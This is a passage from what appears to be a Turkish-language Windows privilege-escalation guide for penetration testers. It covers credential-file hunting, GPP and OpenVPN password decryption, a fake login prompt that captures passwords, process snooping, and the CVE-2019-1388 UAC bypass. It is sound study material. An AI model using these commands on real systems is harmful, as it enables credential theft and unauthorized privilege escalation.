AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee Site Listesi.xml

**SiteList.xml** adlı bir dosyayı arayın

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Önbelleğe Alınmış GPP Parolası

Daha önce, Grup İlkesi Tercihleri (GPP) aracılığıyla bir makine grubuna özel yerel yönetici hesaplarının dağıtılmasını sağlayan bir özellik vardı. Ancak bu yöntemin önemli güvenlik açıkları vardı. İlk olarak, SYSVOL'da XML dosyaları olarak depolanan Grup İlkesi Nesnelerine (GPO'lar) etki alanındaki tüm kullanıcılar erişebiliyordu. İkinci olarak, GPP'lerdeki ve herkese açık olarak belgelenmiş varsayılan bir anahtar kullanılarak AES256 ile şifrelenmiş parolaların şifresi, kimliği doğrulanmış tüm kullanıcılar tarafından çözülebiliyordu. Bu ciddi bir risk oluşturuyordu; çünkü kullanıcıların daha yüksek ayrıcalıklar elde etmesine olanak tanıyabilirdi.

Bu riski azaltmak için, boş olmayan bir "cpassword" alanı içeren yerel olarak önbelleğe alınmış GPP dosyalarını tarayan bir işlev geliştirildi. Böyle bir dosya bulunduğunda işlev parolanın şifresini çözer ve özel bir PowerShell nesnesi döndürür. Bu nesne, güvenlik açığının belirlenmesine ve giderilmesine yardımcı olmak için GPP ve dosyanın konumu hakkında ayrıntılar içerir.

Bu dosyaları `C:\ProgramData\Microsoft\Group Policy\history` konumunda veya _**C:\Documents ve Settings\All Users\Application Data\Microsoft\Group Policy\history** (W Vista öncesi)_ konumunda arayın:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**cPassword'ın şifresini çözmek için:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Parolaları almak için crackmapexec kullanma:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS Web Yapılandırması

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Kimlik bilgileri içeren web.config örneği:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>IIS web kök dizinindeki yedek arşivler

Sunulan bir web kök dizinine doğrudan yerleştirilmiş eski bir ZIP yedeği, önceki yapılandırma dosyalarını ve yeniden kullanılabilir kimlik bilgilerini açığa çıkarabilir. Bunu bir veri açığı olarak değerlendirmeden önce sitenin yapılandırılmış fiziksel yolunu ve arşivin HTTP üzerinden gerçekten erişilebilir olup olmadığını kontrol edin. Varsayılan `C:\inetpub\wwwroot` yolu yalnızca olası bir konumdur. Hızlı bir yerel envanter, arşivleri açmadan adları ve boyutları listeleyebilir:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Bir arşiv adı, içinde gizli bilgi bulunduğunu veya kurtarılan bir kimlik bilgisinin daha yüksek ayrıcalıklar sağladığını kanıtlamaz.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN kimlik bilgileri

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Günlükler

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Kimlik bilgilerini isteyin

Gerekli bilgilere sahip olabileceğini düşünüyorsanız kullanıcıdan **kendi kimlik bilgilerini, hatta başka bir kullanıcının kimlik bilgilerini girmesini her zaman isteyebilirsiniz** (istemciden doğrudan **kimlik bilgilerini** **istemek** gerçekten **risklidir**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Kimlik bilgileri içerebilecek olası dosya adları**

Bir süre önce **açık metin** veya **Base64** biçiminde **parolalar** içerdiği bilinen dosyalar

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Password Safe uzantısı olmayan dosya listesi varyantı

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Password Safe v3 veritabanlarında genellikle `.psafe3` uzantısı kullanılır. Eşleşen bir dosya adını şifrelenmiş bir kasa adayı olarak değerlendirin; bu dosyanın bulunması, dosyayı okuyabileceğiniz, kilidini açabileceğiniz veya içinde saklanan kimlik bilgilerini kullanabileceğiniz anlamına gelmez. Bu tür dosyaların nerede saklandığını incelerken erişilebilir kullanıcı profillerini ve yapılandırılmış dosya paylaşım kök dizinlerini kontrol edin.

Okunabilir bir KeePass `.kdbx` dosyası da yalnızca şifrelenmiş bir kasa için ipucudur. Kilidini açmak için gerçek ana parola ve yapılandırılmış tüm anahtar dosyası veya hesap faktörleri gerekir. Yetkili bir incelemede bir girdide LM:NT karma çifti bulunursa, [karma ile kimlik doğrulamayı](../ntlm/README.md#pass-the-hash) değerlendirmeden önce adı geçen hesabı ve NT karmasının güncel olup olmadığını ve hedefin NTLM hizmeti tarafından kabul edilip edilmediğini doğrulayın. Bir kasa girdisi tek başına Administrator veya SYSTEM hakları sağlamaz; uzaktan hizmet erişiminin, hesap haklarının ve ayrı bir hizmet yürütme adımının da geçerli olması gerekir. Envanter raporunda kasa yolu ve okunabilirlik belirtilmeli, veritabanı veya saklanan kimlik bilgileri yazdırılmamalıdır.

Önerilen dosyaların tümünde arama yapın:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Password Safe uzantısı olmayan arama komutu varyantı

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Geri Dönüşüm Kutusu'ndaki kimlik bilgileri

İçindeki kimlik bilgilerini aramak için Kutuyu da kontrol etmelisiniz

Silinmiş yedekleri ve yapılandırma arşivlerini, ayrıca adında açıkça kimlik bilgilerinden söz edilen dosyaları bulmak için erişilebilir Geri Dönüşüm Kutusu öğelerini de kontrol edin. İşe yarayabilecek bir `.7z`, `.zip` veya `.rar` yedek dosyası aylar öncesine ait olabilir ve sıradan bir dosya adına sahip olabilir. Windows, özgün yolu ve silinme zamanını bir `$I` kaydında, silinen dosyayı ise eşleşen `$R` girdisinde saklar; bir arşivi açmadan önce meta verileri ve mevcut kimliğin okuma erişimini inceleyin. Görünürlük birime, kullanıcı SID'sine ve dosya izinlerine bağlıdır; bu nedenle boş bir liste, kurtarılabilir bir yedek bulunmadığını kanıtlamaz. Arşiv adını, geçerli bir sır içerdiğinin kanıtı olarak değil, incelenecek bir aday olarak değerlendirin.

Erişilebilir, silinmiş bir `.pfx` dosyası **kod imzalama** için de bir ipucu olabilir. Erişilebilir bir özel anahtar içeriyorsa, bu anahtar değiştirilmiş bir PowerShell betiğini imzalayabilir; [PowerShell, özel anahtara sahip bir kod imzalama sertifikası gerektirir](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), ve [AppLocker yayıncı kuralları, imzalayanın kimliğini ve kural kapsamını değerlendirir](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Hesaplar arası yürütme için geçerli kimliğin tam olarak ilgili betiği değiştirebilmesi, ortaya çıkan imzayı betik ve hedef hesap için kabul eden etkin bir kural ve betiği gerçekten çalıştıran bir zamanlanmış görev ya da daha yüksek ayrıcalıklı başka bir tüketici gerekir. Tek başına bir `.pfx` dosya adı, sertifika konusu veya yazılabilir betik bu zinciri kanıtlamaz. Özel anahtar materyalini açmadan veya görevi tetiklemeden önce meta verileri, ACL'leri, ilkeyi ve zamanlanmış komutu inceleyin.

Kimlik bilgilerine ilişkin ipuçları için erişilebilir mesajlaşma istemcisi profil veritabanlarını, notları ve alınan dosyaları da inceleyin. Bir BitLocker kurtarma dışa aktarımı HTML veya TXT biçiminde, bazen adlandırılmış bir yedek arşivinin içinde saklanabilir. Bu tür materyaller, eski yedekleri içeren ayrı bir şifrelenmiş veri birimine erişim sağlayabilir; birimi ve arşivi yalnızca erişim yetkiniz varsa inceleyin. Bir yedek `NTDS.dit` içeriyorsa, çevrimdışı etki alanı kimlik bilgilerinin kurtarılması için [yedekleme ve ayrıcalıklı gruplar iş akışında](../active-directory-methodology/privileged-groups-and-token-privileges.md) açıklandığı gibi eşleşen `SYSTEM` hive'ı da gerekir. Dosya adları ve kilitli bir birim, kullanılabilir bir kurtarma anahtarının veya etki alanı yedeğinin bulunduğunu tek başına kanıtlamaz.

Çeşitli programlar tarafından kaydedilmiş **parolaları kurtarmak** için şunları kullanabilirsiniz: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Kayıt defterinde

**Kimlik bilgileri içerebilecek diğer kayıt defteri anahtarları**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Kayıt defterinden OpenSSH anahtarlarını çıkarın.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Tarayıcı geçmişi

**Chrome veya Firefox** parolalarının saklandığı veritabanlarını kontrol etmelisiniz.\
**Chrome, Edge veya Firefox** parolalarının saklandığı veritabanlarını kontrol etmelisiniz.\
Ayrıca tarayıcıların geçmişini, yer işaretlerini ve sık kullanılanlarını kontrol edin; bazı **parolalar** orada saklanıyor olabilir.

Geçerli kullanıcının standart Edge **Default** profili için `Login Data`, `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default` konumunda; `Local State` ise üst dizin olan `User Data` dizinindedir. [Microsoft varsayılan profil konumunu belgeliyor](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); başka bir profil veya `UserDataDir` ilkesi bu konumu değiştirebilir. Dosyaların mevcut olması yalnızca bir kimlik bilgisi deposuna ilişkin ipucudur: dosyaların okunabilir olduğunu, ilgili kullanıcının DPAPI bağlamının veya yetkili başka bir anahtar materyalinin kullanılabildiğini ve kayıtlı bir oturum açma bilgisinin daha ayrıcalıklı bir hesaba ait olup olmadığını doğrulayın. Yalnızca yolları listelemek için veritabanını açmak veya şifresi çözülmüş parolaları yazdırmak gerekmez.

Firefox için [Mozilla,](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) bir profilin `key4.db` ve `logins.json` dosyalarının eşleşen anahtar ve şifrelenmiş oturum açma dosyaları olduğunu belgeliyor. Bu dosyaların mevcut olması yalnızca bir ipucudur: kimlik bilgilerinin kullanılabilir olduğu sonucuna varmadan önce her iki dosyanın da okunabilir olup olmadığını, kayıtlı girişlerin bulunup bulunmadığını ve anahtarın bir Birincil Parolayla korunup korunmadığını kontrol edin. Kurtarılan bir kimlik bilgisi etki alanı hesabına aitse, bu hesabın etkin grup denetimi haklarını ve grubun [LAPS parolasını okuma veya şifresini çözme haklarını](../active-directory-methodology/laps.md) ayrı ayrı inceleyin; yalnızca tarayıcı kalıntıları bir yönetici erişim yolunun bulunduğunu kanıtlamaz.

Tarayıcılardan parola çıkarmaya yönelik araçlar:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**COM DLL Üzerine Yazma**

**Bileşen Nesne Modeli (COM)** , Windows işletim sisteminde yerleşik olarak bulunan ve farklı dillerdeki yazılım bileşenleri arasında **iletişim kurulmasını** sağlayan bir teknolojidir. Her COM bileşeni **bir sınıf kimliği (CLSID) aracılığıyla tanımlanır** ve her bileşen, arayüz kimlikleri (IID'ler) aracılığıyla tanımlanan bir veya daha fazla arayüz üzerinden işlevsellik sunar.

COM sınıfları ve arayüzleri sırasıyla kayıt defterinde **HKEY\CLASSES\ROOT\CLSID** ve **HKEY\CLASSES\ROOT\Interface** altında tanımlanır. Bu kayıt defteri, **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.** birleştirilerek oluşturulur.

Bu kayıt defterinin CLSID'leri içinde, **InProcServer32** alt kayıt defterini bulabilirsiniz. Bu kayıt defteri, bir **varsayılan değeri** ile bir **DLL** 'e işaret eder ve **ThreadingModel** adlı değeri **Apartment** (Tek İş Parçacıklı), **Free** (Çok İş Parçacıklı), **Both** (Tek veya Çok İş Parçacıklı) ya da **Neutral** (İş Parçacığından Bağımsız) olabilir.

![Tarayıcı Geçmişi - COM DLL Üzerine Yazma: Bu kayıt defterinin CLSID'leri içinde, bir DLL'ye işaret eden varsayılan değeri ve ... değerini içeren InProcServer32 alt kayıt defterini bulabilirsiniz.](<../../images/image (729).png>)

Temel olarak, çalıştırılacak DLL'lerden herhangi birinin **üzerine yazabilirseniz** , bu DLL farklı bir kullanıcı tarafından çalıştırılacaksa **ayrıcalıkları yükseltebilirsiniz** .

Saldırganların kalıcılık mekanizması olarak COM ele geçirmeyi nasıl kullandığını öğrenmek için şuraya bakın:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Dosyalarda ve kayıt defterinde genel parola araması**

**Dosya içeriğinde arama**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Belirli bir dosya adına sahip dosyayı arama**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Kayıt defterinde anahtar adlarını ve parolaları arama**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Parola arayan araçlar

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **bir msf eklentisidir.** Bu eklentiyi, kurbanın sisteminde kimlik bilgilerini arayan her Metasploit POST modülünü **otomatik olarak çalıştırmak** için oluşturdum.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite), bu sayfada belirtilen parolaları içeren tüm dosyaları otomatik olarak arar.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne), bir sistemden parola çıkarmak için kullanılan bir başka harika araçtır.

[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) aracı, bu verileri düz metin olarak kaydeden çeşitli araçların **oturumlarını**, **kullanıcı adlarını** ve **parolalarını** arar (PuTTY, WinSCP, FileZilla, SuperPuTTY ve RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Sızdırılmış Tanıtıcılar

SYSTEM olarak çalışan bir işlemin **yeni bir işlem açtığını** (`OpenProcess()`) **tam erişimle** düşünün. Aynı işlem **ayrıca yeni bir işlem oluşturur** (`CreateProcess()`) ve **ana işlemin tüm açık tanıtıcılarını devralan düşük ayrıcalıklı** bu işlemi başlatır.\
Ardından, **düşük ayrıcalıklı işleme tam erişiminiz varsa**, `OpenProcess()` ile oluşturulan **ayrıcalıklı işleme ait açık tanıtıcıyı** alabilir ve **bir kabuk kodu enjekte edebilirsiniz**.\
[Bu güvenlik açığının **nasıl tespit edilip istismar edileceği** hakkında daha fazla bilgi için bu örneği okuyun.](leaked-handle-exploitation.md)\
[Farklı izin düzeylerine sahip (yalnızca tam erişim değil) süreçler ve iş parçacıkları tarafından devralınan daha fazla açık tanıtıcının nasıl test edilip kötüye kullanılacağına dair daha kapsamlı bir açıklama için **bu diğer gönderiyi okuyun**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Adlandırılmış Boru İstemcisinin Kimliğine Bürünme

**Boru** olarak adlandırılan paylaşımlı bellek bölümleri, süreçler arası iletişimi ve veri aktarımını sağlar.

Windows, ilgisiz süreçlerin farklı ağlar üzerinden bile veri paylaşmasına olanak tanıyan **Adlandırılmış Borular** adlı bir özellik sunar. Bu, rollerin **adlandırılmış boru sunucusu** ve **adlandırılmış boru istemcisi** olarak tanımlandığı istemci/sunucu mimarisine benzer.

Bir **istemci** bir boru üzerinden veri gönderdiğinde, boruyu kuran **sunucu** , gerekli **SeImpersonate** haklarına sahip olması koşuluyla **istemcinin** kimliğini **üstlenebilir** . Taklit edebileceğiniz bir boru üzerinden iletişim kuran **ayrıcalıklı bir süreci** tespit etmek, kurduğunuz boruyla etkileşime girdikten sonra bu sürecin kimliğini üstlenerek **daha yüksek ayrıcalıklar elde etme** fırsatı sunar. Böyle bir saldırıyı gerçekleştirme yönergeleri için [**burada**](named-pipe-client-impersonation.md) ve [**burada**](#from-high-integrity-to-system) yararlı kılavuzlar bulabilirsiniz.

Ayrıca aşağıdaki araç, burp gibi bir araçla adlandırılmış boru iletişimini **kesmenizi sağlar:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **ve bu araç, ayrıcalık yükseltme yollarını bulmak için tüm boruları listeleyip görüntülemenizi sağlar** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrv uzaktan DWORD yazma yoluyla RCE

Telephony hizmeti (TapiSrv), sunucu modunda `\\pipe\\tapsrv` (MS-TRP) uç noktasını kullanıma sunar. Uzaktan kimliği doğrulanmış bir istemci, posta yuvası tabanlı eşzamansız olay yolunu kötüye kullanarak `ClientAttach` işlemini, `NETWORK SERVICE` tarafından yazılabilir mevcut herhangi bir dosyaya rastgele bir **4 baytlık yazma** işlemine dönüştürebilir; ardından Telephony yöneticisi haklarını elde edip hizmet olarak rastgele bir DLL yükleyebilir. İşleyişin tamamı:

- `pszDomainUser` değeri yazılabilir mevcut bir yola ayarlanmış `ClientAttach` → hizmet, dosyayı `CreateFileW(..., OPEN_EXISTING)` üzerinden açar ve eşzamansız olay yazmaları için kullanır.
- Her olay, saldırganın denetimindeki `InitContext` değerini `Initialize` üzerinden bu tanıtıcıya yazar. `LRegisterRequestRecipient` (`Req_Func 61`) ile bir hat uygulaması kaydedin, `TRequestMakeCall` (`Req_Func 121`) tetikleyin, `GetAsyncEvents` (`Req_Func 0`) üzerinden alın, ardından deterministik yazmaları yinelemek için kaydı silin/kapatın.
- `C:\Windows\TAPI\tsec.ini` dosyasındaki `[TapiAdministrators]` grubuna kendinizi ekleyin, yeniden bağlanın ve ardından hizmetin `NETWORK SERVICE` olarak `TSPI_providerUIIdentify` işlevini çalıştırması için rastgele bir DLL yolu ile `GetUIDllName` çağrısı yapın.

Daha fazla ayrıntı:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Çeşitli

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Windows'ta bir şeyleri çalıştırabilen dosya uzantıları

Şu sayfaya göz atın **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Markdown oluşturucuları üzerinden protokol işleyicisi / ShellExecute kötüye kullanımı

`ShellExecuteExW`'ye iletilen tıklanabilir Markdown bağlantıları tehlikeli URI işleyicilerini (`file:`, `ms-appinstaller:` veya kayıtlı herhangi bir şema) tetikleyebilir ve saldırganın denetimindeki dosyaları geçerli kullanıcı olarak çalıştırabilir. Bkz.:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Parolalar için Komut Satırlarını İzleme**

Kullanıcı olarak bir kabuk elde ettiğinizde, **kimlik bilgilerini komut satırında ileten** zamanlanmış görevler veya çalışan başka süreçler olabilir. Aşağıdaki betik, süreç komut satırlarını iki saniyede bir yakalar ve geçerli durumu önceki durumla karşılaştırarak farklılıkları gösterir.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Süreçlerden parola çalma

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Düşük ayrıcalıklı kullanıcıdan NT\AUTHORITY SYSTEM'e (CVE-2019-1388) / UAC Atlatma

Grafik arayüze (konsol veya RDP üzerinden) erişiminiz varsa ve UAC etkinse, Microsoft Windows'un bazı sürümlerinde ayrıcalıksız bir kullanıcıdan bir terminali veya "NT\AUTHORITY SYSTEM" gibi başka herhangi bir süreci çalıştırmak mümkündür.

Bu, aynı güvenlik açığını kullanarak ayrıcalıkları yükseltmeyi ve UAC'yi aynı anda atlatmayı mümkün kılar. Ayrıca herhangi bir şey yüklemek gerekmez ve işlem sırasında kullanılan ikili dosya Microsoft tarafından imzalanmış ve yayımlanmıştır.

Etkilenen sistemlerden bazıları şunlardır:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Bu güvenlik açığından yararlanmak için aşağıdaki adımları uygulamak gerekir:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Gerekli tüm dosya ve bilgiler aşağıdaki GitHub deposunda bulunur:

